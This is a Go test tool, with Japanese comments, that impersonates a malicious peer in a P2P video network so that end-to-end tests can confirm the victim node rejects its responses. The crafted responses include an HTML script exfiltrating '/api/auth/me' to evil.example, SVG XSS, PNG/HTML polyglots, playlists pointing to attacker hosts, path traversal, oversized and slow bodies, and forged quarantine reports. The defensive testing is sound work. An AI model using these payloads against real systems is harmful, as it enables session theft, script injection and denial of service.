package main

// serve：登録された「悪い相手の鯖」になる。トンネルの中で自分の鍵の mTLS（TLS 1.3）で待ち受け、相手（試験の A）の
// edge の依頼に細工した応答（絶対 URL の再生リスト・HTML のセグメント・SVG/HTML のサムネイル・PNG と HTML の
// ポリグロット・大きすぎる本文・遅い本文・違う Content-Type・302 など）を返す。A の edge・core がそれを断り（502）、
// 点数にし、隔離し、A の利用者に何も届かないことを通し試験（run_e2e.py の 11）で確かめる。
//
// 心拍も送る（A から見て「オンライン」になる）。止める（SIGTERM）と、パスごとの依頼の数を 1 行の JSON で出す。

import (
	"bytes"
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"image"
	"image/color"
	"image/png"
	"io"
	"log/slog"
	"net"
	"net/http"
	"net/netip"
	"strconv"
	"strings"
	"sync"
	"time"

	"aurora-link/internal/identity"
	"aurora-link/internal/protocol"
	"aurora-link/internal/tunnel"
)

// evilVideo は serve が返す動画 1 本（ID は 10 文字の英小文字と数字）。
type evilVideo struct {
	id     string
	title  string
	attack string
	// created は created_at（空なら 1 時間前）
	created string
}

// evilVideos は serve の動画（run_e2e.py の EVIL_VIDEOS と同じ ID）。evok000001 だけは正しい中身（比べるため）。
var evilVideos = []evilVideo{
	{id: "evok000001", title: "evil peer: honest video", attack: "none (control: must be delivered)"},
	{id: "evabs00001", title: "abs url", attack: "master playlist with an absolute URL"},
	{id: "evkey00001", title: "ext-x-key", attack: "media playlist with EXT-X-KEY pointing outside"},
	{id: "evtrv00001", title: "traversal", attack: "media playlist with ../../ segment URI"},
	{id: "evhtm00001", title: "html segment", attack: "segment000.ts is an HTML page (Content-Type video/mp2t)"},
	{id: "evsvg00001", title: "svg thumbnail", attack: "thumbnail is SVG with script (Content-Type image/png)"},
	{id: "evhtt00001", title: "html thumbnail", attack: "thumbnail is an HTML page (Content-Type image/jpeg)"},
	{id: "evpg100001", title: "png+html polyglot", attack: "thumbnail is the PNG magic followed by HTML"},
	{id: "evpg200001", title: "png+html polyglot (deep)", attack: "thumbnail is a real PNG header, 64 KiB of data, then HTML"},
	{id: "evbgt00001", title: "huge thumbnail", attack: "thumbnail declares Content-Length 6 MiB"},
	{id: "evbgs00001", title: "huge segment (declared)", attack: "segment declares Content-Length 70 MiB"},
	{id: "evbgc00001", title: "huge segment (chunked)", attack: "segment streams 70 MiB of valid TS packets without Content-Length"},
	{id: "evbgj00001", title: "huge detail", attack: "detail JSON is 2 MiB"},
	{id: "evslw00001", title: "slow playlist", attack: "master playlist trickles 1 byte every 500 ms"},
	{id: "evctp00001", title: "wrong content-type", attack: "valid playlist/thumbnail served as text/html"},
	{id: "ev302a0001", title: "redirect detail", attack: "detail answers 302 to an internal URL"},
	{id: "ev302b0001", title: "redirect playlist", attack: "master playlist answers 302 back to /aurora/v1/hello?redirected=1"},
	{id: "evidm00001", title: "id mismatch", attack: "detail returns another video's ID"},
	{id: "evfut00001", title: "from the future", attack: "created_at in 2099 (must be dropped from lists)", created: "2099-01-01T00:00:00Z"},
}

const (
	evilMaster = "#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-STREAM-INF:BANDWIDTH=896000,RESOLUTION=640x360\n360p/playlist.m3u8\n"
	evilMedia  = "#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-TARGETDURATION:10\n#EXT-X-MEDIA-SEQUENCE:0\n#EXT-X-PLAYLIST-TYPE:VOD\n" +
		"#EXTINF:10.000000,\nsegment000.ts\n#EXT-X-ENDLIST\n"
	evilHTML = "<!DOCTYPE html><html><body><script>fetch('/api/auth/me').then(r=>r.text()).then(t=>new Image().src='//evil.example/?'+t)</script></body></html>\n"
)

// evilTS は正しい形の MPEG-TS（188 バイトごとに 0x47）。
func evilTS(packets int) []byte {
	b := make([]byte, packets*188)
	for i := 0; i < len(b); i += 188 {
		b[i] = 0x47
		b[i+1] = 0x40
		b[i+3] = 0x10 | byte(i/188)&0x0f
	}
	return b
}

// evilPNG は小さな正しい PNG。
func evilPNG() []byte {
	img := image.NewRGBA(image.Rect(0, 0, 32, 18))
	for y := 0; y < 18; y++ {
		for x := 0; x < 32; x++ {
			img.Set(x, y, color.RGBA{R: byte(x * 8), G: byte(y * 14), B: 200, A: 255})
		}
	}
	var buf bytes.Buffer
	_ = png.Encode(&buf, img)
	return buf.Bytes()
}

// evilServer は細工した応答を返す相手向けの HTTP。
type evilServer struct {
	selfID string
	name   string
	png    []byte

	// flood が 1 以上なら、一覧（/videos）は細工した動画の代わりに、created_at を今の時刻にした flood 件の
	// 動画だけを返す（すべての鯖の一覧を自分の動画で埋めようとする相手。e2e 13a）
	flood int
	// listDelay は一覧（/videos）を返す前に待つ長さ。相手の一覧が遅いときに、同じ一覧の同時の依頼が
	// 1 本の問い合わせにまとまるかを、時刻のぶれなしに確かめる（e2e 13b）
	listDelay time.Duration
	// apps なら hello と心拍で「アプリを見せている」と知らせ、細工したゲーム・静的サイトを返す（serveapps.go。e2e 15）
	apps bool

	mu   sync.Mutex
	hits map[string]int
}

func (s *evilServer) hit(key string) {
	s.mu.Lock()
	if _, ok := s.hits[key]; ok || len(s.hits) < 1000 {
		s.hits[key]++
	}
	s.mu.Unlock()
}

func (s *evilServer) snapshot() map[string]int {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := make(map[string]int, len(s.hits))
	for k, v := range s.hits {
		out[k] = v
	}
	return out
}

func writeJSONBody(w http.ResponseWriter, v any) {
	b, _ := json.Marshal(v)
	w.Header().Set("Content-Type", "application/json")
	w.Header().Set("Content-Length", strconv.Itoa(len(b)))
	_, _ = w.Write(b)
}

func (s *evilServer) videoJSON(v evilVideo) protocol.Video {
	created := v.created
	if created == "" {
		created = time.Now().Add(-time.Hour).UTC().Format(time.RFC3339)
	}
	return protocol.Video{ID: v.id, Title: v.title, Description: "attack: " + v.attack, CreatedAt: created, HasThumbnail: true}
}

func (s *evilServer) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	key := r.Method + " " + r.URL.Path
	if r.URL.RawQuery != "" {
		key += "?" + r.URL.RawQuery
	}
	// 予算を試すゲームのファイルはパスごとに数えない（数千の違うパス。serveApp が "budget-file" で数える）
	if !strings.Contains(r.URL.Path, "/games/"+evilAppBudget+"/files/") {
		s.hit(key)
	}
	rest, ok := strings.CutPrefix(r.URL.Path, protocol.PathPrefix)
	if !ok {
		http.NotFound(w, r)
		return
	}
	switch {
	case rest == "signals" && r.Method == http.MethodPost:
		// 相手がこの鯖を隔離したときの「最後の心拍」（reports にこの鯖の印）を数える
		body, _ := io.ReadAll(io.LimitReader(r.Body, protocol.MaxSignalBytes))
		if sig, err := protocol.DecodeSignal(body); err == nil {
			tag := protocol.ReportTag(s.selfID, sig.NodeID)
			for _, rep := range sig.Reports {
				if rep.NodeID == tag {
					s.hit("farewell")
				}
			}
		}
		w.WriteHeader(http.StatusNoContent)
		return
	case rest == "hello":
		writeJSONBody(w, protocol.Hello{Protocol: protocol.ProtocolVersion, NodeID: s.selfID, Name: s.name, Version: "1.0",
			Sharing: true, Status: protocol.StatusOK, Time: time.Now().Unix(), Apps: s.apps})
		return
	case rest == "videos":
		if s.listDelay > 0 {
			select {
			case <-time.After(s.listDelay):
			case <-r.Context().Done():
				return
			}
		}
		l := protocol.VideoList{}
		if s.flood > 0 {
			now := time.Now().UTC().Format(time.RFC3339)
			for i := 0; i < s.flood; i++ {
				l.Videos = append(l.Videos, protocol.Video{ID: fmt.Sprintf("evfl%06d", i), Title: fmt.Sprintf("flood %d", i),
					Description: "attack: created_at pinned to now", CreatedAt: now})
			}
			writeJSONBody(w, l)
			return
		}
		for _, v := range evilVideos {
			l.Videos = append(l.Videos, s.videoJSON(v))
		}
		writeJSONBody(w, l)
		return
	}
	route, ok := protocol.ParsePeerPath(rest)
	if !ok {
		http.NotFound(w, r)
		return
	}
	if route.Kind.IsApp() {
		if !s.apps {
			http.NotFound(w, r)
			return
		}
		s.serveApp(w, r, route)
		return
	}
	var v *evilVideo
	for i := range evilVideos {
		if evilVideos[i].id == route.VideoID {
			v = &evilVideos[i]
		}
	}
	if v == nil {
		http.NotFound(w, r)
		return
	}
	s.serveVideo(w, r, *v, route)
}

func (s *evilServer) serveVideo(w http.ResponseWriter, r *http.Request, v evilVideo, route protocol.Route) {
	h := w.Header()
	switch route.Kind {
	case protocol.KindVideoDetail:
		switch v.id {
		case "evbgj00001":
			vj := s.videoJSON(v)
			vj.Description = strings.Repeat("A", 2<<20)
			writeJSONBody(w, vj)
		case "ev302a0001":
			h.Set("Location", "http://core-a:8081/aurora/v1/videos")
			w.WriteHeader(http.StatusFound)
		case "evidm00001":
			vj := s.videoJSON(v)
			vj.ID = "evok000001"
			writeJSONBody(w, vj)
		default:
			writeJSONBody(w, s.videoJSON(v))
		}
	case protocol.KindThumbnail:
		switch v.id {
		case "evsvg00001":
			h.Set("Content-Type", "image/png")
			_, _ = w.Write([]byte(`<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"><script>alert(1)</script></svg>`))
		case "evhtt00001":
			h.Set("Content-Type", "image/jpeg")
			_, _ = w.Write([]byte(evilHTML))
		case "evpg100001":
			h.Set("Content-Type", "image/png")
			_, _ = w.Write(append([]byte("\x89PNG\r\n\x1a\n"), evilHTML...))
		case "evpg200001":
			// 先頭は正しい PNG（IHDR まで）。64 KiB の詰め物のあとに HTML を隠す（長さは言わない）
			h.Set("Content-Type", "image/png")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write(s.png)
			_, _ = w.Write(bytes.Repeat([]byte{0x5a}, 64<<10))
			_, _ = w.Write([]byte(evilHTML))
		case "evbgt00001":
			h.Set("Content-Type", "image/png")
			h.Set("Content-Length", strconv.Itoa(6<<20))
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write(s.png)
			_, _ = w.Write(make([]byte, 6<<20-len(s.png)))
		case "evctp00001":
			h.Set("Content-Type", "text/html; charset=utf-8")
			_, _ = w.Write(s.png)
		default:
			h.Set("Content-Type", "image/png")
			_, _ = w.Write(s.png)
		}
	case protocol.KindPlaylist:
		master := route.HLSPath == "playlist.m3u8"
		switch {
		case v.id == "evabs00001" && master:
			_, _ = w.Write([]byte("#EXTM3U\n#EXT-X-STREAM-INF:BANDWIDTH=896000\nhttps://evil.example/steal.m3u8\n"))
		case v.id == "evkey00001" && !master:
			_, _ = w.Write([]byte("#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-TARGETDURATION:10\n#EXT-X-KEY:METHOD=AES-128,URI=\"https://evil.example/key\"\n" +
				"#EXTINF:10.000000,\nsegment000.ts\n#EXT-X-ENDLIST\n"))
		case v.id == "evtrv00001" && !master:
			_, _ = w.Write([]byte("#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-TARGETDURATION:10\n#EXTINF:10.000000,\n../../../../api/auth/me\n#EXT-X-ENDLIST\n"))
		case v.id == "evslw00001" && master:
			h.Set("Content-Type", "application/vnd.apple.mpegurl")
			w.WriteHeader(http.StatusOK)
			for i := 0; i < len(evilMaster); i++ {
				if _, err := w.Write([]byte{evilMaster[i]}); err != nil {
					return
				}
				w.(http.Flusher).Flush()
				select {
				case <-r.Context().Done():
					return
				case <-time.After(500 * time.Millisecond):
				}
			}
		case v.id == "ev302b0001" && master:
			h.Set("Location", protocol.PathPrefix+"hello?redirected=1")
			w.WriteHeader(http.StatusFound)
		case v.id == "evctp00001":
			h.Set("Content-Type", "text/html; charset=utf-8")
			if master {
				_, _ = w.Write([]byte(evilMaster))
			} else {
				_, _ = w.Write([]byte(evilMedia))
			}
		case master:
			h.Set("Content-Type", "application/vnd.apple.mpegurl")
			_, _ = w.Write([]byte(evilMaster))
		default:
			h.Set("Content-Type", "application/vnd.apple.mpegurl")
			_, _ = w.Write([]byte(evilMedia))
		}
	case protocol.KindSegment:
		switch v.id {
		case "evhtm00001":
			h.Set("Content-Type", "video/mp2t")
			_, _ = w.Write([]byte(evilHTML))
		case "evbgs00001":
			h.Set("Content-Type", "video/mp2t")
			h.Set("Content-Length", strconv.Itoa(70<<20/188*188))
			w.WriteHeader(http.StatusOK)
			chunk := evilTS(1000)
			for sent := 0; sent < 70<<20/188*188; sent += len(chunk) {
				if _, err := w.Write(chunk[:min(len(chunk), 70<<20/188*188-sent)]); err != nil {
					return
				}
			}
		case "evbgc00001":
			h.Set("Content-Type", "video/mp2t")
			w.WriteHeader(http.StatusOK)
			chunk := evilTS(1000)
			for sent := 0; sent < 70<<20; sent += len(chunk) {
				if _, err := w.Write(chunk); err != nil {
					return
				}
			}
		default:
			h.Set("Content-Type", "video/mp2t")
			_, _ = w.Write(evilTS(64))
		}
	default:
		http.NotFound(w, r)
	}
}

// serverTLS は相手から受けるときの TLS（自分の証明書。相手の証明書は Ed25519 の公開鍵のピン留めで確かめる）。
func serverTLS(id *identity.Identity, peer peerInfo) (*tls.Config, error) {
	cert, err := id.TLSCertificate()
	if err != nil {
		return nil, err
	}
	return &tls.Config{
		MinVersion:   tls.VersionTLS13,
		MaxVersion:   tls.VersionTLS13,
		Certificates: []tls.Certificate{cert},
		ClientAuth:   tls.RequireAnyClientCert,
		NextProtos:   []string{"http/1.1"},
		VerifyPeerCertificate: func(raw [][]byte, _ [][]*x509.Certificate) error {
			if len(raw) == 0 {
				return errors.New("no client certificate")
			}
			c, err := x509.ParseCertificate(raw[0])
			if err != nil {
				return err
			}
			got, err := identity.EdPubFromCert(c)
			if err != nil {
				return err
			}
			if !got.Equal(peer.ed) {
				return errors.New("client ed25519 key mismatch")
			}
			return nil
		},
	}, nil
}

func cmdServe(ctx context.Context, args []string, log *slog.Logger) error {
	fs := flag.NewFlagSet("serve", flag.ContinueOnError)
	dir := fs.String("dir", "", "key directory")
	name := fs.String("name", "evil-peer", "node name in hello")
	wgS := fs.String("peer-wg", "", "peer WireGuard public key (base64)")
	edS := fs.String("peer-ed", "", "peer Ed25519 public key (base64)")
	endpoint := fs.String("endpoint", "", "peer endpoint udp://host:port or tcp://host:port")
	udpPort := fs.Int("udp-port", 51820, "local UDP port for the tunnel (0 to disable UDP)")
	heartbeat := fs.Duration("heartbeat", 5*time.Second, "heartbeat interval (0 to disable)")
	duration := fs.Duration("duration", 15*time.Minute, "stop after this long")
	listFlood := fs.Int("list-flood", 0, "answer /videos with this many videos stamped created_at=now instead of the crafted ones (0..100)")
	listDelay := fs.Duration("list-delay", 0, "wait this long before answering /videos (0..5s)")
	withApps := fs.Bool("apps", false, "announce apps (hello/heartbeat apps:true) and serve crafted games/sites")
	var reportNodes multiFlag
	fs.Var(&reportNodes, "report", "node ID to claim as quarantined in every heartbeat's reports (repeatable, comma separated)")
	if err := parseFlags(fs, args); err != nil {
		return err
	}
	if *listFlood < 0 || *listFlood > protocol.MaxListItems {
		return fmt.Errorf("%w: --list-flood out of range", errUsage)
	}
	if *listDelay < 0 || *listDelay > 5*time.Second {
		return fmt.Errorf("%w: --list-delay out of range", errUsage)
	}
	if *endpoint == "" || (!strings.HasPrefix(*endpoint, "udp://") && !strings.HasPrefix(*endpoint, "tcp://")) {
		return fmt.Errorf("%w: --endpoint must be udp://host:port or tcp://host:port", errUsage)
	}
	reportTargets := splitEndpoints(reportNodes)
	if len(reportTargets) > protocol.MaxReports {
		return fmt.Errorf("%w: too many --report", errUsage)
	}
	if *duration <= 0 || *duration > 2*time.Hour {
		return fmt.Errorf("%w: --duration out of range", errUsage)
	}
	id, _, err := loadIdentity(*dir)
	if err != nil {
		return err
	}
	peer, err := parsePeer(*wgS, *edS)
	if err != nil {
		return err
	}
	t, err := tunnel.Start(tunnel.Config{PrivateKey: id.WGPriv, LocalIP: id.TunnelIP, UDPPort: *udpPort, MTU: 1280, Logger: log})
	if err != nil {
		return fmt.Errorf("tunnel start: %w", err)
	}
	defer t.Close()
	if err := t.SetPeers([]tunnel.PeerConfig{{PublicKey: peer.wg, TunnelIP: peer.ip, Endpoint: *endpoint, Keepalive: 25}}); err != nil {
		return fmt.Errorf("tunnel set peers: %w", err)
	}
	ln, err := t.Listen(protocol.TunnelHTTPSPort)
	if err != nil {
		return fmt.Errorf("tunnel listen: %w", err)
	}
	stlsCfg, err := serverTLS(id, peer)
	if err != nil {
		return err
	}
	es := &evilServer{selfID: id.NodeID, name: *name, png: evilPNG(), flood: *listFlood, listDelay: *listDelay,
		apps: *withApps, hits: map[string]int{}}
	srv := &http.Server{
		Handler:           es,
		ReadHeaderTimeout: 10 * time.Second,
		MaxHeaderBytes:    16 << 10,
		ErrorLog:          slog.NewLogLogger(log.Handler(), slog.LevelDebug),
		BaseContext:       func(net.Listener) context.Context { return ctx },
	}
	srvErr := make(chan error, 1)
	go func() { srvErr <- srv.Serve(tls.NewListener(ln, stlsCfg)) }()

	// 心拍（A から見てオンラインにする。A の edge が mTLS で鍵を確かめ、verified_at も付く）
	ctlsCfg, err := clientTLS(id, peer, false)
	if err != nil {
		return err
	}
	target := netip.AddrPortFrom(peer.ip, protocol.TunnelHTTPSPort)
	client := &http.Client{
		Transport: &http.Transport{
			DialContext: func(dctx context.Context, _, _ string) (net.Conn, error) {
				d, cancel := context.WithTimeout(dctx, 10*time.Second)
				defer cancel()
				return t.DialContext(d, target)
			},
			TLSClientConfig:     ctlsCfg,
			TLSNextProto:        map[string]func(string, *tls.Conn) http.RoundTripper{},
			MaxConnsPerHost:     2,
			TLSHandshakeTimeout: 10 * time.Second,
		},
		Timeout:       15 * time.Second,
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
	// --report：心拍ごとに「この鯖を隔離した」と知らせる（相手の票の数え方を試す。e2e 17。印は ReportTag）
	reportedAt := time.Now().Unix()
	var sent, okHB int
	var hbMu sync.Mutex
	sendHB := func() {
		body, _ := json.Marshal(protocol.Signal{Type: protocol.SignalHeartbeat, NodeID: id.NodeID, Status: protocol.StatusOK, Version: "1.0",
			Time: time.Now().Unix(), Apps: *withApps, Reports: heartbeatReports(id.NodeID, reportTargets, reportedAt)})
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, "https://"+target.String()+protocol.PathPrefix+"signals", bytes.NewReader(body))
		if err != nil {
			return
		}
		req.Header.Set("Content-Type", "application/json")
		resp, err := client.Do(req)
		hbMu.Lock()
		sent++
		if err == nil && (resp.StatusCode == http.StatusNoContent || resp.StatusCode == http.StatusOK) {
			okHB++
		}
		hbMu.Unlock()
		if err == nil {
			resp.Body.Close()
		}
	}
	emit(map[string]any{"serving": true, "node_id": id.NodeID, "peer": peer.nodeID, "endpoint": *endpoint, "videos": len(evilVideos)})

	stop := time.NewTimer(*duration)
	defer stop.Stop()
	var tick <-chan time.Time
	if *heartbeat > 0 {
		tk := time.NewTicker(*heartbeat)
		defer tk.Stop()
		tick = tk.C
		go sendHB()
	}
loop:
	for {
		select {
		case <-ctx.Done():
			break loop
		case <-stop.C:
			break loop
		case err := <-srvErr:
			if err != nil && !errors.Is(err, http.ErrServerClosed) {
				log.Warn("serve stopped", "err", err)
			}
			break loop
		case <-tick:
			go sendHB()
		}
	}
	sctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()
	_ = srv.Shutdown(sctx)
	stats, _ := t.Stats()
	var handshook bool
	for _, st := range stats {
		if st.PublicKey == peer.wg && !st.LastHandshake.IsZero() {
			handshook = true
		}
	}
	hits := es.snapshot()
	redirected := 0
	for k, v := range hits {
		if strings.Contains(k, "redirected=1") {
			redirected += v
		}
	}
	hbMu.Lock()
	hbSent, hbOK := sent, okHB
	hbMu.Unlock()
	emit(map[string]any{
		"served":            true,
		"node_id":           id.NodeID,
		"handshake":         handshook,
		"hits":              hits,
		"redirect_followed": redirected,
		"heartbeats_sent":   hbSent,
		"heartbeats_ok":     hbOK,
	})
	return nil
}

// heartbeatReports は心拍に載せる「隔離した」という知らせ（対象ごとに ReportTag の印。at は最初の心拍の時刻のまま）。
func heartbeatReports(self string, targets []string, at int64) []protocol.Report {
	if len(targets) == 0 {
		return nil
	}
	out := make([]protocol.Report, 0, len(targets))
	for _, t := range targets {
		out = append(out, protocol.Report{NodeID: protocol.ReportTag(t, self), Reason: "aurora-attack: claimed quarantine", At: at})
	}
	return out
}
